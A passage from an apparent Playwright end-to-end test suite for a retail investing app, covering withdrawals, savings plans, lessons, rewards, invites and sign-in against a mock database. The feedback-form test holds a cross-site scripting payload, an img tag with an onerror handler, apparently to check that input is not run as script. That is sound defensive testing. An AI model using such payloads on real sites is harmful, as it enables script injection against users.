        assert await pg.locator("#prc").count() == 0
        await pg.reload(); await pg.wait_for_timeout(1500)
        assert await pg.locator("#prc").count() == 0, "Not now should hide the offer until next month"
        await pg.evaluate("() => { const [S, r] = %s; delete r.data.settings.payReal; localStorage.MOCKDB = JSON.stringify(S); }" % jake)
        await pg.reload(); await pg.wait_for_timeout(1500)
        await pg.click("#prcyes"); await pg.wait_for_timeout(900)
        row = await pg.evaluate("(() => %s[1].data)()" % jake)
        assert row["quiz"]["pay"] == {"kind": "share", "low": 800, "high": 3500, "share": 10, "from": "payday"} and row["quiz"]["monthly"] == 80, row["quiz"]
        assert any("Monthly saving set from Payday Split: about $80 to $350 a month" in h["what"] for h in row["history"]), "the change should be in their history"
        assert await pg.locator("#prc").count() == 0, "once the plan uses the real numbers, the offer goes away"
        assert "(in a slow month)" in await pg.inner_text("label[for=smnow]")
        assert await pg.evaluate("(() => { const q = {monthly: 80, pay: {kind: 'share', low: 800, high: 3500, share: 10}}; setMonthly(q, 105); const a = q.pay.share; setMonthly(q, 900); return a === 13.13 && !q.pay && q.monthly === 900; })()"), "a raise should move the share, and past the slow month's pay it becomes a fixed amount"
        await pg.goto(B+"#home"); await pg.wait_for_timeout(800)
        gtxt = await pg.inner_text(".gmeter >> xpath=ancestor::div[contains(@class,'card')][1]")
        assert "You add about $80 to $350 a month. This counts the slow month" in gtxt, gtxt
        await pg.evaluate("""k => { const [S, r] = %s, o = JSON.parse(k); r.data.quiz = o.quiz; if (o.payday) r.data.settings.payday = o.payday; else delete r.data.settings.payday;
            delete r.data.settings.payReal; localStorage.MOCKDB = JSON.stringify(S); }""" % jake, keep)
        await pg.goto(B+"#goals"); await pg.reload(); await pg.wait_for_timeout(1500)
        # --- "stay the course" (#107): markets are down, so a withdrawal pauses first; "Keep my plan" sends nothing
        before = await pg.evaluate("window.__mockDB().requests.length")
        await pg.fill("#wamt", "500"); await pg.click("#wgo"); await pg.wait_for_timeout(300)
        assert await pg.locator("dialog.stay[open]").count() == 1, "a withdrawal while markets are down should pause first"
        assert "1.2 percentage points" in await pg.inner_text("dialog.stay")
        await pg.locator("dialog.stay").screenshot(path=os.path.join(HERE, "stay_course.png"))
        await pg.click("#sc-keep"); await pg.wait_for_timeout(300)
        assert await pg.evaluate("window.__mockDB().requests.length") == before, "'Keep my plan' shouldn't send the withdrawal"
        await pg.fill("#wamt", "500"); await pg.click("#wgo"); await pg.wait_for_timeout(300); await pg.click("#sc-go"); await pg.wait_for_timeout(600)
        assert await pg.evaluate("window.__mockDB().requests.length") == before + 1, "'Continue anyway' should send it"
        # never twice (#245): a double tap, then a lost connection and a second try, each send one request
        n = await pg.evaluate("window.__mockDB().requests.length")
        await pg.fill("#wamt", "510"); await pg.click("#wgo"); await pg.wait_for_timeout(300)
        await pg.evaluate("() => { window.__slow = 300; const b = document.querySelector('#sc-go'); b.click(); b.click(); document.querySelector('#wgo').click(); }")
        assert await pg.is_disabled("#wgo"), "the button should be off while the request is on its way"
        await pg.wait_for_timeout(900); await pg.evaluate("window.__slow = 0")
        assert await pg.evaluate("window.__mockDB().requests.length") == n + 1, "two taps should send one withdrawal request"
        await pg.evaluate("window.__loseAnswer = 1"); await pg.fill("#wamt", "520")
        for saved in ("first try: saved, but the answer is lost", "second try"):
            await pg.click("#wgo"); await pg.wait_for_timeout(300); await pg.click("#sc-go"); await pg.wait_for_timeout(500)
            if saved != "second try":
                assert "won’t be sent twice" in await pg.evaluate("[...document.querySelectorAll('.toast')].pop().textContent"), saved
        assert await pg.evaluate("window.__mockDB().requests.filter(r => r.amount === 520).length") == 1, "trying again after a lost connection shouldn't send a second request"
        assert await pg.evaluate("window.__mockDB().client_data.some(r => (r.data.history || []).some(h => /Paused before choosing to take out .*: kept the plan/.test(h.what)))"), "the choice should be in their history"
        before = await pg.evaluate("window.__mockDB().requests.length")
        await pg.fill("#wamt", "700"); await pg.click("#wgo"); await pg.wait_for_timeout(300); await pg.click("#sc-later"); await pg.wait_for_timeout(500)
        assert await pg.evaluate("window.__mockDB().requests.length") == before, "'Decide tomorrow' shouldn't send the withdrawal"
        pz = await pg.evaluate("(window.__mockDB().client_data.find(r => r.data && r.data.pause) || {data: {}}).data.pause")
        assert pz and pz["back"] == "#goals" and "take out" in pz["what"], f"'Decide tomorrow' should remember what they paused: {pz}"
        await pg.goto(B+"#home"); await pg.wait_for_timeout(500)
        assert await pg.locator(".pauseCard").count() == 0, "the pause comes back tomorrow, not today"
        await pg.evaluate("""() => { const S = window.__mockDB(), r = S.client_data.find(r => r.data && r.data.pause); r.data.pause.at = '2020-01-01T12:00:00Z'; localStorage.MOCKDB = JSON.stringify(S); }""")
        await pg.reload(); await pg.wait_for_timeout(1500)
        assert await pg.locator(".pauseCard").count() == 1 and "Still want to take out" in await pg.inner_text(".pauseCard"), "the next day, Home should bring the pause back"
        assert "yesterday" not in (await pg.inner_text(".pauseCard")).lower(), "an older pause shows its date, not 'yesterday'"
        # a pause late last night (already the next day in UTC) comes back today; one from today doesn't (#505)
        put = """([when, h, m]) => { const S = window.__mockDB(), r = S.client_data.find(r => r.data && r.data.pause), d = new Date(); d.setDate(d.getDate() + when); d.setHours(h, m, 0, 0); r.data.pause.at = d.toISOString(); localStorage.MOCKDB = JSON.stringify(S); }"""
        await pg.evaluate(put, [0, 0, 1]); await pg.reload(); await pg.wait_for_timeout(1500); assert await pg.locator(".pauseCard").count() == 0, "a pause from today waits for tomorrow"
        await pg.evaluate(put, [-1, 23, 30]); await pg.reload(); await pg.wait_for_timeout(1500)
        assert "yesterday" in (await pg.inner_text(".pauseCard")).lower(), "a pause from last night should be back today"
        # a birthday year that lowers the plan: Home says so until they've seen it, and the yearly check-in keeps its date (#505)
        kept = await pg.evaluate("""() => { const S = window.__mockDB(), r = S.client_data.find(r => r.data && r.data.pause), was = JSON.stringify(r.data); r.data.agreed = r.data.agreed || {date: '2026-01-01'}; delete r.data.checkin; delete r.data.checkupHint; r.data.planAdjust = 0;
          r.data.quiz = {...r.data.quiz, born: new Date().getFullYear() - 51, retire: 65, emergency: 'no', drop: 'buy', swing: 'max', past: 'held', lump: 'never', income: 'steady', goal: 'retire'};
          r.data.plan = {mix: {stocks: 75, 'US stocks': 50, 'World stocks': 25, Bonds: 25}, made: '2020-01-02'}; localStorage.MOCKDB = JSON.stringify(S); return was; }""")
        await pg.reload(); await pg.wait_for_selector(".planNote"); await pg.wait_for_timeout(1500); note = await pg.inner_text(".planNote")
        assert "from 75% stocks to 60%" in note and "no emergency fund" in note, note
        plan = await pg.evaluate("window.__mockDB().client_data.find(r => r.data && r.data.pause).data.plan"); assert plan["mix"]["stocks"] == 60 and plan["reviewed"] == "2020-01-02", plan
        assert "Yearly check-in" in await pg.inner_text("main"), "an automatic change shouldn't restart the yearly check-in"
        await pg.click("#pnok"); await pg.wait_for_timeout(500); await pg.reload(); await pg.wait_for_timeout(1500); assert await pg.locator(".planNote").count() == 0, "Got it should put the note away"
        await pg.evaluate("was => { const S = window.__mockDB(); S.client_data.find(r => r.data && r.data.pause).data = JSON.parse(was); localStorage.MOCKDB = JSON.stringify(S); }", kept); await pg.reload(); await pg.wait_for_timeout(1500)
        await pg.click("#pkeep"); await pg.wait_for_timeout(500)
        assert await pg.locator(".pauseCard").count() == 0 and not await pg.evaluate("window.__mockDB().client_data.some(r => r.data && r.data.pause)"), "Keep my plan should clear it"
        # Back while the pause is open closes it and counts as "not now": nothing is left on top of the next page to send it
        await pg.goto(B+"#goals"); await pg.wait_for_timeout(600)
        before, kept = await pg.evaluate("window.__mockDB().requests.length"), "window.__mockDB().client_data.flatMap(r => r.data.history || []).filter(h => h.what === 'Paused before choosing to take out $530: kept the plan').length"
        await pg.fill("#wamt", "530"); await pg.click("#wgo"); await pg.wait_for_selector("dialog.stay[open]")
        await pg.go_back(); await pg.wait_for_url("**/#home"); await pg.wait_for_timeout(900)
        assert await pg.locator("dialog").count() == 0, "the pause stayed open over the next page"
        assert await pg.evaluate("window.__mockDB().requests.length") == before and await pg.evaluate(kept) == 1
        # a withdrawal can't be bigger than the account; the exact balance still works
        await pg.goto(B+"#goals"); await pg.wait_for_timeout(600)
        have = round(await pg.evaluate("window.__mockDB().portfolios.find(x => x.id === 'client_x').snapshot.plan.equity"), 2)
        assert await pg.inner_text("#wleft") == f"You have ${have:,.2f}."
        await pg.fill("#wamt", "500"); assert await pg.inner_text("#wleft") == f"That would leave ${have - 500:,.2f}."
        await pg.fill("#wamt", f"{have + .01:.2f}"); assert "more than you can take out" in await pg.inner_text("#wleft")
        await pg.click("#wgo"); await pg.wait_for_timeout(300)
        assert f"You have ${have:,.2f}. Enter that much or less." in await pg.evaluate(msgs) and await pg.locator("dialog.stay").count() == 0 and await pg.evaluate("window.__mockDB().requests.length") == before
        await pg.fill("#wamt", f"{have:.2f}"); assert await pg.inner_text("#wleft") == "That would leave $0.00."
        await pg.click("#wgo"); await pg.wait_for_selector("dialog.stay[open]"); await pg.click("#sc-go"); await pg.wait_for_timeout(600)
        assert await pg.evaluate("window.__mockDB().requests.slice(-1)[0].amount") == have and await pg.evaluate("window.__mockDB().requests.length") == before + 1, "taking out everything should still work"
        # free money at work (#174): 50% of the first 6%, putting in 3% of $60,000 leaves $900 a year on the table
        await pg.goto(B+"#goals"); await pg.wait_for_timeout(600)
        await pg.click('#matchcard [data-k="offers"][data-v="yes"]'); await pg.click('#matchcard [data-k="matches"][data-v="yes"]')
        await pg.select_option("#mform", "50-6"); await pg.fill("#mput", "3"); await pg.fill("#mpay", "60000"); await pg.wait_for_timeout(200)
        mo = await pg.inner_text("#mout")
        assert "$900 a year" in mo and "6% of your pay" in mo, "the match check should show what's left on the table and what to put in: " + mo
        await pg.click("#msave"); await pg.wait_for_timeout(400)
        await pg.goto(B+"#home"); await pg.wait_for_timeout(600)
        assert await pg.locator(".matchNudge").count() == 1 and "$900 a year" in await pg.inner_text(".matchNudge"), "Home should point out the missed match"
        await pg.click("#mdone"); await pg.wait_for_timeout(500)
        assert await pg.locator(".matchNudge").count() == 0, "after changing it at work, the card goes away"
        assert await pg.evaluate("window.__mockDB().client_data.find(r => r.data && r.data.match).data.match.put") == 6
        # a retake of the questions records which answers changed (#166)
        await pg.evaluate("""() => { const S = window.__mockDB(), r = S.client_data.find(r => r.data && r.data.quiz && r.data.plan);
            r.data.reviewFrom = {at: new Date().toISOString(), why: 'Retook the questions', quiz: Object.assign({}, r.data.quiz, {retire: 60})}; localStorage.MOCKDB = JSON.stringify(S); }""")
        await pg.goto(B+"#plan"); await pg.reload(); await pg.wait_for_timeout(1500)
        await pg.click("#ok"); await pg.wait_for_timeout(600)
        if await pg.locator("dialog.stay[open]").count(): await pg.click("#sc-go"); await pg.wait_for_timeout(600)
        rv = await pg.evaluate("window.__mockDB().client_data.find(r => r.data && (r.data.reviews || []).length).data.reviews")
        assert rv[0]["result"] == "updated" and any(c.startswith("Retire at: 60 → ") for c in rv[0]["changes"]), f"a retake should record which answers changed: {rv[0]}"
        lp = await ctx.new_page(); await lp.goto(B.split("#")[0] + "legal/brochure.html"); await lp.screenshot(path=os.path.join(HERE, "phone_legal.png"), full_page=False); await lp.close()
        # --- tester program (#51): welcome card, feedback form (an empty one is refused), saved to their own data
        await pg.goto(B+"#home"); await pg.wait_for_timeout(600)
        assert "Welcome to the Ellesmont test group" in await pg.inner_text("main"), "testers should see the welcome card"
        await pg.click("#bw"); await pg.wait_for_timeout(500)
        assert "Welcome to the Ellesmont test group" not in await pg.inner_text("main"), "'Got it' should hide the welcome card"
        await pg.goto(B+"#feedback"); await pg.wait_for_timeout(500)
        await pg.click("#ff button[type=submit]"); await pg.wait_for_timeout(300)
        assert await pg.evaluate("window.__mockDB().client_data.every(r => !(r.data && r.data.beta && r.data.beta.feedback))"), "empty feedback shouldn't be saved"
        await pg.click('.scale [data-v="4"]'); await pg.select_option("#fq_where", "Home")
        await pg.fill("#fq_confusing", 'The chart labels were small <img src=x onerror="window.__pwned2=1">'); await pg.check("#fq_followup")
        await pg.click("#ff button[type=submit]"); await pg.wait_for_timeout(800)
        assert await pg.evaluate("window.__mockDB().client_data.some(r => r.data && r.data.beta && (r.data.beta.feedback || []).some(f => f.answers.ease === 4 && f.answers.where === 'Home'))"), "feedback should be saved"
        assert "What you've sent" in await pg.inner_text("main")
        await pg.screenshot(path=os.path.join(HERE, "phone_feedback.png"), full_page=True)
        # --- goals and milestones (#50): a milestone shows once on Home, the Plan page lists them, the goal ring
        await pg.goto(B+"#home"); await pg.wait_for_timeout(700)
        assert await pg.locator("#mscard").count() == 1, "a newly reached milestone should show on Home"
        await pg.click("#msok"); await pg.wait_for_timeout(500)
        assert await pg.locator("#mscard").count() == 0, "'Nice' should put the milestone away"
        assert await pg.evaluate("window.__mockDB().client_data.some(r => r.data && r.data.milestones && r.data.milestones.funded && r.data.milestones.funded.seen)"), "milestones should be saved"
        await pg.goto(B+"#goals"); await pg.wait_for_timeout(500)
        ms = await pg.inner_text("main"); assert "Milestones" in ms and "You started" in ms and "Next" in ms, "Plan should list milestones, done and next"
        await pg.screenshot(path=os.path.join(HERE, "phone_milestones.png"), full_page=True)
        # Income illustration only. It must leave paycheck inputs unchanged.
        demo = pg.locator(".incomeDemo")
        assert not await demo.locator("#incShare").is_visible()
        pay_before = (await pg.is_checked("#pon"), await pg.input_value("#pamt"))
        await demo.locator("summary").click()
        for pct in (0, 50, 100):
            await demo.locator(f'[data-reinvest="{pct}"]').click()
            assert await pg.input_value("#incShare") == str(pct)
            assert await pg.inner_text("#incBack") == f"${1.2 * pct:.2f}"
        await pg.press("#incShare", "ArrowLeft")
        assert await pg.inner_text("#incCash") == "$1.20"
        assert not await demo.locator('button[aria-pressed="true"]').count()
        assert pay_before == (await pg.is_checked("#pon"), await pg.input_value("#pamt"))
        await demo.locator("summary").click()
        # --- flexible retirement paycheck: guidance on the amount, saved with the flexible choice
        assert await pg.locator(".historyMix .lowPoint").count() == 3
        assert await pg.evaluate("!document.querySelector('.whatIf') || (document.querySelector('.whatIf').compareDocumentPosition(document.querySelector('.historyMix')) & 4)")
        assert "$100" in await pg.inner_text(".historyMix")
        print("PAYCHECK CARD:", await pg.locator("#pamt").count())
        if await pg.locator("#pamt").count():
            assert await pg.is_checked("#pflex"), "flexible should be the default for a new paycheck"
            await pg.fill("#pamt", "1500")
            preview = await pg.inner_text("#payRange")
            assert all(amount in preview for amount in ("$1,200", "$1,350", "$1,500", "$1,650")), preview
            await pg.uncheck("#pflex")
            assert not await pg.is_visible("#payRange")
            await pg.check("#pflex")
            await pg.fill("#pamt", "100000"); await pg.dispatch_event("#pamt", "input")
            assert "That's high" in await pg.inner_text("#prate"), "a very high paycheck should be flagged: " + await pg.inner_text("#prate")
            await pg.check("#pon"); await pg.fill("#pamt", "60"); await pg.fill("#pst", "2027-01"); await pg.click("#psave"); await pg.wait_for_timeout(400)
            pc = await pg.evaluate("(window.__mockDB().client_data.find(r => r.data && r.data.settings && r.data.settings.paycheck) || {data:{settings:{}}}).data.settings.paycheck")
            assert pc and pc.get("on") and pc.get("flex") is True and pc.get("amount") == 60, "the paycheck should save with flexible on: " + str(pc)
        # --- talk to a person (#108): phone needs a real number, the request is saved and listed
        await pg.goto(B+"#talk"); await pg.wait_for_timeout(500)
        assert "can't give personal investment, tax or legal advice" in await pg.inner_text("main")
        await pg.check('[name="how"][value="phone"]'); await pg.fill("#tph", "555"); await pg.fill("#twhen", "Weekday evenings")
        await pg.click("#tf2 button[type=submit]"); await pg.wait_for_timeout(300)
        assert await pg.evaluate("window.__mockDB().client_data.every(r => !(r.data && r.data.talk))"), "a short phone number shouldn't be accepted"
        await pg.fill("#tph", "(555) 123-4567"); await pg.fill("#tabout", "How does rebalancing work?"); await pg.click("#tf2 button[type=submit]"); await pg.wait_for_timeout(600)
        assert "You asked" in await pg.inner_text("main") and await pg.evaluate("window.__mockDB().client_data.some(r => r.data && (r.data.talk || []).some(t => t.phone === '(555) 123-4567'))"), "the call request should be saved"
        await pg.screenshot(path=os.path.join(HERE, "phone_talk.png"), full_page=True)
        # --- sign again when a document changes (#114): an old fingerprint shows the card, signing clears it
        await pg.evaluate("""() => { const S = window.__mockDB(), r = S.client_data.find(x => x.data && x.data.agreed && x.data.agreed.docs && x.data.agreed.docs.agreement);
            r.data.agreed.docs.agreement = Object.assign({}, r.data.agreed.docs.agreement, {sha: '0000old'}); localStorage.MOCKDB = JSON.stringify(S); }""")
        await pg.goto(B+"#home"); await pg.reload(); await pg.wait_for_timeout(1500)
        upd = await pg.inner_text("#docupd"); print("DOC UPDATE:", upd[:200].replace("\n"," | "))
        assert "A document was updated" in upd and "Client agreement" in upd and "Takes effect on" in upd, "Home should ask to sign the changed agreement, with 30 days' notice"
        await pg.locator("#docupd").screenshot(path=os.path.join(HERE, "doc_update.png"))
        await pg.click('#docupd a[href="#resign"]'); await pg.wait_for_timeout(800)
        sigs = await pg.evaluate("window.__mockDB().signatures.length")
        await pg.check('[data-rs="agreement"]'); await pg.fill("#rsig", await pg.evaluate("window.__mockDB().client_data.find(x => x.data && x.data.agreed && x.data.agreed.docs).data.profile.name"))
        await pg.click("#rsign"); await pg.wait_for_timeout(1500)
        assert await pg.evaluate("window.__mockDB().signatures.length") == sigs + 1, "signing should add one signature for the changed document"
        assert await pg.locator("#docupd .card").count() == 0, "after signing, the card should go away"
        # --- motion layer: the big value ends on the real number, taps ripple and clean up, nothing stays hidden,
        #     and "reduce motion" turns it all off
        await pg.goto(B+"#home"); await pg.wait_for_timeout(1800)
        amt = await pg.inner_text("#amt"); cents = await pg.locator("#amt .cents").count()
        import re as _re
        assert cents == 1 and _re.fullmatch(r"\$[\d,]+\.\d\d", amt.strip()), f"the portfolio value should show dollars and smaller cents, got {amt}"
        await pg.dispatch_event("#tabs a[href='#goals']", "pointerdown", {"clientX": 30, "clientY": 820, "button": 0})
        assert await pg.locator("#tabs .rip-box").count() == 1, "tapping should start a ripple"
        await pg.wait_for_timeout(1000)
        assert await pg.locator(".rip-box").count() == 0, "ripples should clean up after themselves"
        # a page that loads first (#330): leaving Learn before its lessons arrive keeps the page you moved to, with no error
        async def slow_learn(route): await asyncio.sleep(1.2); await route.continue_()
        await pg.route("**/learn.json", slow_learn)
        await pg.reload(); await pg.wait_for_timeout(1200); n_err = len(errs)
        await pg.evaluate("location.hash = '#learn'"); await pg.wait_for_timeout(150); await pg.evaluate("location.hash = '#home'"); await pg.wait_for_timeout(1900)
        assert "Short lessons about investing" not in await pg.inner_text("#view") and await pg.locator("nav.tabs a[href='#home'][aria-current=page]").count() == 1, "Learn loaded after we left: it shouldn't draw over Home"
        assert len(errs) == n_err, errs[n_err:]
        await pg.unroute("**/learn.json", slow_learn)
        await pg.goto(B+"#learn"); await pg.wait_for_timeout(300)
        await pg.evaluate("async () => { for (let y = 0; y <= document.body.scrollHeight; y += 250) { scrollTo(0, y); await new Promise(r => setTimeout(r, 80)); } }")
        await pg.wait_for_timeout(1600)
        assert await pg.locator("#view .rv").count() == 0, "after scrolling, nothing should still be hidden by the reveal animation"
        # page changes: the wash and the sliding tab highlight start, then leave nothing behind
        await pg.goto(B+"#activity"); await pg.wait_for_timeout(60)
        assert await pg.evaluate("document.documentElement.dataset.nav") == "fwd", "going to a later tab should wash in from the right"
        assert await pg.locator("#tabs .tabink").count() == 1, "the tab highlight should slide to the new tab"
        await pg.wait_for_timeout(900)
        assert await pg.evaluate("document.documentElement.dataset.nav === undefined"), "the page-change marker should clear when the wash ends"
        assert await pg.locator("#tabs .tabink").count() == 0 and await pg.evaluate("document.querySelector('#tabs a[aria-current=page]').style.backgroundColor === ''"), "the sliding highlight should clean up"
        assert "Activity" in await pg.inner_text("main h1"), "the new page should be on screen after the wash"
        await pg.goto(B+"#home"); await pg.wait_for_timeout(60)
        assert await pg.evaluate("document.documentElement.dataset.nav") == "back", "going to an earlier tab should wash in from the left"
        await pg.wait_for_timeout(900)
        await pg.emulate_media(reduced_motion="reduce"); await pg.goto(B+"#goals"); await pg.wait_for_timeout(500)
        assert all(float(x) >= 12 for x in await pg.evaluate("[...document.querySelectorAll('.ring span')].map(s => parseFloat(getComputedStyle(s).fontSize))")), "ring labels should be 12px or more"
        th0 = await pg.evaluate("document.documentElement.dataset.theme"); await pg.click("#appearance")
        assert await pg.evaluate("document.documentElement.dataset.theme") != th0 and not await pg.evaluate("document.documentElement.dataset.vt"), "with reduced motion the theme should switch at once, no circle"
        await pg.click("#appearance"); await pg.wait_for_timeout(100)
        assert await pg.locator("#tabs .tabink").count() == 0 and await pg.evaluate("document.documentElement.dataset.nav === undefined"), "with reduce motion on, page changes shouldn't animate"
        assert await pg.locator("#view .rv").count() == 0, "with reduce motion on, nothing should animate in"
        await pg.emulate_media(reduced_motion="no-preference"); await pg.evaluate("scrollTo(0, 0)")
        # --- Learn (#48): the lesson list, a lesson with its quick check, and "read" remembered
        await pg.goto(B+"#learn"); await pg.wait_for_timeout(600)
        NLESSONS = len(json.load(open(os.path.join(REPO, "learn.json")))["lessons"])
        assert await pg.locator("a.card.lesson").count() == NLESSONS, f"Learn should list all {NLESSONS} lessons"
        assert await pg.locator('nav.tabs a[href="#learn"][aria-current=page]').count() == 1, "Learn should be a tab"
        await pg.screenshot(path=os.path.join(HERE, "phone_learn.png"), full_page=True)
        await pg.click('a.card.lesson[href="#learn/stocks-bonds"]'); await pg.wait_for_timeout(500)
        assert "A bond is a loan you make" in await pg.inner_text("main")
        await pg.click('#lcheck [data-k="0"]'); await pg.wait_for_timeout(150)
        assert (await pg.inner_text("#lwhy")).startswith("Not quite."), "a wrong answer should say so"
        await pg.click('#lcheck [data-k="1"]'); await pg.wait_for_timeout(150)
        assert (await pg.inner_text("#lwhy")).startswith("Right."), "the right answer should say so"
        marks = await pg.evaluate("""() => [...document.querySelectorAll('#lcheck [data-k]')].map(b => getComputedStyle(b, '::before').content)""")
        assert '"✓"' in marks and '"✕"' not in marks, f"the right answer should get a check mark, and the earlier wrong one lose its x: {marks}"
        await pg.screenshot(path=os.path.join(HERE, "phone_lesson.png"), full_page=True)
        await pg.click("#ldone"); await pg.wait_for_timeout(700)
        assert pg.url.endswith("#learn/rebalancing"), "Next lesson should open the second lesson"
        assert await pg.evaluate("window.__mockDB().client_data.some(r => r.data && r.data.learn && r.data.learn.read && r.data.learn.read['stocks-bonds'])"), "a finished lesson should be remembered"
        await pg.goto(B+"#learn"); await pg.wait_for_timeout(500)
        assert f"1 of {NLESSONS} badges" in " ".join((await pg.inner_text("#lbadges")).split()), "the right answer + reading should earn the first badge"
        # one piece of the ridge for each badge: only the earned one is folded up, every piece says its badge's name, and a new one folds up once
        ridge = await pg.evaluate("[...document.querySelectorAll('#lbadges .rdg button')].map(b => [b.classList.contains('got'), b.classList.contains('fresh'), b.getAttribute('aria-label'), b.getBoundingClientRect().height >= 43])")
        titles = [l["title"] for l in json.load(open(os.path.join(REPO, "learn.json")))["lessons"]]
        assert ridge == [[i == 0, i == 0, t + (": earned" if i == 0 else ": not earned yet"), True] for i, t in enumerate(titles)], ridge
        await pg.click("#lbadges .rdg li:nth-child(3) button"); assert (await pg.inner_text("#rdgSay")).startswith(titles[2]), "tapping a piece should show its badge's name"
        assert await pg.evaluate("document.querySelector('a.card.lesson').getBoundingClientRect().top + scrollY") < 520, "the badges shouldn't push the first lesson down the page"
        await pg.reload(); await pg.wait_for_selector("#lbadges .rdg"); assert await pg.locator("#lbadges .rdg .fresh").count() == 0, "a badge folds up once, not every visit"
        assert await pg.locator("a.card.lesson.done").count() == 1 and await pg.locator('a.card.lesson.done[href="#learn/stocks-bonds"]').count() == 1, "the lesson route should mark the read lesson as done"
        # --- rewards (#144): every lesson with its quick check right earns the course reward
        for lid in [l["id"] for l in json.load(open(os.path.join(REPO, "learn.json")))["lessons"]][1:]:
            ans = [l for l in json.load(open(os.path.join(REPO, "learn.json")))["lessons"] if l["id"] == lid][0]["check"]["answer"]
            await pg.goto(B+"#learn/"+lid); await pg.wait_for_timeout(400)
            if lid == "uneven-pay":
                assert await pg.get_attribute("#lessonPayday", "href") == "#payday"
                assert "taxes" in (await pg.inner_text(f'#lcheck [data-k="{ans}"]')).lower()
            await pg.click(f'#lcheck [data-k="{ans}"]'); await pg.wait_for_timeout(120); await pg.click("#ldone"); await pg.wait_for_timeout(400)
        await pg.goto(B+"#learn"); await pg.wait_for_timeout(500)
        lb = await pg.inner_text("#lbadges"); print("BADGES:", lb.replace("\n", " | ")[:200])
        OLD_RW = (datetime.date.today() + datetime.timedelta(days=AHEAD)).isoformat() < "2027-01-15"   # rewards got smaller from Jan 15, 2027; earlier ones keep the old amounts
        assert "Investing basics: done" in lb and ("3 fee-free months" if OLD_RW else "1 fee-free month") in lb, "finishing every lesson should earn the course reward"
        await pg.screenshot(path=os.path.join(HERE, "phone_badges.png"), full_page=True)
        await pg.goto(B+"#rewards"); await pg.wait_for_timeout(700)
        rw = await pg.inner_text("#rwbox"); print("REWARDS:", rw.replace("\n", " | ")[:220])
        assert ("keep your 3 fee-free months" in rw) == OLD_RW
        assert ("From the Learn lessons: 3" if OLD_RW else "From the Learn lessons: 1") in rw, "the rewards page should count the lesson months"
        assert "Invite a friend: 1 fee-free month each" in rw.replace("\n", " ") or "Invite a friend: 1 fee-free month each" in await pg.inner_text("main"), "the rewards page should show the new, smaller invite reward"
        jake_link = await pg.input_value("#rwlink"); jake_code = jake_link.split("ref=")[1]
        assert len(jake_code) == 8, "there should be an invite link with a code"
        await pg.screenshot(path=os.path.join(HERE, "phone_rewards.png"), full_page=True)
        await pg.goto(B+"#settings"); await pg.wait_for_timeout(400)
        async with pg.expect_download() as dl: await pg.click("#exp")
        mine = json.load(open(await (await dl.value).path())); assert mine.get("agreed", {}).get("docs"), "Download my data should be a real file with what they signed"
        await pg.click("#out1"); await pg.wait_for_url("**/#welcome")
        await pg.wait_for_selector(".intro")
        assert await pg.evaluate("window.__mockDB().lastScope === 'local' && !window.__mockDB().session")
        await pg.goto(B+"#learn/taxes"); await pg.wait_for_timeout(600)
        assert "The one-year line" in await pg.inner_text("main"), "lessons should open without signing in"
        # --- invite link: the friend sees who pays whom, signs up, and the invite is recorded once
        await pg.goto(B.split("#")[0].split("?")[0] + "?ref=" + jake_code + "#signup"); await pg.wait_for_timeout(700)
        assert "?ref=" not in pg.url, "the invite code should be tidied out of the address bar"
        note = await pg.inner_text("#refnote"); assert "A friend invited you" in note and "not someone we hire" in note, "the friend should see the invite and that the inviter is rewarded"
        await pg.evaluate("() => { const S = window.__mockDB(); S.app_settings.find(r => r.key === 'signup_mode').value = 'open'; localStorage.setItem('MOCKDB', JSON.stringify(S)); }")
        await pg.fill("#nm","Lee Friend"); await pg.fill("#em","lee@x.com"); await pg.fill("#st","Ohio"); await pg.check("#adult"); await pg.fill("#pw","friendpass2026!")
        await pg.click("#go"); await pg.wait_for_timeout(1200)
        refs = await pg.evaluate("window.__mockDB().referrals || []")
        assert len(refs) == 1, f"joining with an invite should be recorded once, got {refs}"
        assert await pg.evaluate("localStorage.getItem('pf_ref')") is None, "the code should be cleared once used"
        await pg.evaluate("""() => { const S = window.__mockDB(), u = S.users.find(x => x.email === 'lee@x.com'), r = S.client_data.find(x => x.user_id === u.id);
          // Give this test client a plan too, so they have finished onboarding and can open Settings.
          const plan = S.client_data.find(row => row.data && row.data.plan).data.plan;
          r.data = Object.assign({}, r.data, {plan, agreed: {date: '2026-12-15'}, funded: {amount: 1000}}); localStorage.setItem('MOCKDB', JSON.stringify(S)); }""")
        await pg.goto(B+"#rewards"); await pg.reload(); await pg.wait_for_timeout(900)
        fr = await pg.inner_text("main"); print("FRIEND REWARDS:", fr.replace("\n", " | ")[:200])
        assert ("Jake's invite: 6" if OLD_RW else "Jake's invite: 1") in fr, "the friend should get their months once set up"
        await pg.goto(B+"#settings")
        # Simulate server-confirmed enrollment and a canceled then successful passkey.
        await pg.evaluate("""() => {const c = window.supabase.createClient(); c.auth.registerPasskey = async () => ({data:{id:'device'}}); }""")
        await pg.goto(B+"#profile"); await pg.wait_for_selector("#profileOut")
        await pg.goto(B+"#settings")
        await pg.click("#enrollDevice")
        await pg.wait_for_selector("#keepDevice")
        await pg.evaluate(idle, 121); await pg.reload()
        await pg.click("#unlockDevice")
        await pg.wait_for_selector("#unlockError:not(:empty)")
        await pg.evaluate("""() => {const c = window.supabase.createClient(); c.auth.signInWithPasskey = () => c.auth.getSession(); }""")
        await pg.click("#unlockDevice")
        await pg.wait_for_selector("#keepDevice")
        await pg.click("#outall")
        await pg.wait_for_url("**/#signin")
        assert await pg.evaluate("!localStorage.getItem('ballastline.personal.v1')")
        await pg.wait_for_selector("#useEmail")
        assert not await pg.locator("#pw").count()
        await pg.click("#useEmail")
        await pg.wait_for_selector("#pw")
        assert await pg.evaluate("window.__mockDB().lastScope === 'global' && !window.__mockDB().session")
        # --- someone who arrives through Google: no state yet, so the app asks before anything else
        await pg.evaluate("""() => { const S = window.__mockDB(), u = {id: 'ug' + (S.seq++), email: 'gina@gmail.com', user_metadata: {full_name: 'Gina Google'}, app_metadata: {provider: 'google'}};
          S.users.push(u); S.profiles.push({id: u.id, email: u.email, full_name: 'Gina Google', role: 'client', created_at: new Date().toISOString()});
          S.session = {uid: u.id, aal: 'aal1'}; localStorage.setItem('MOCKDB', JSON.stringify(S)); }""")
        await pg.goto(B+"#home"); await pg.reload(); await pg.wait_for_timeout(900)
        assert "About you" in await pg.inner_text("main") and await pg.input_value("#nm") == "Gina Google", "a Google sign-up should be asked for their state first"
        await pg.fill("#st", "Texas"); await pg.check("#adult"); await pg.click("#f button[type=submit]"); await pg.wait_for_timeout(700)
        assert "#quiz" in pg.url, "after the state they go on to the questions"
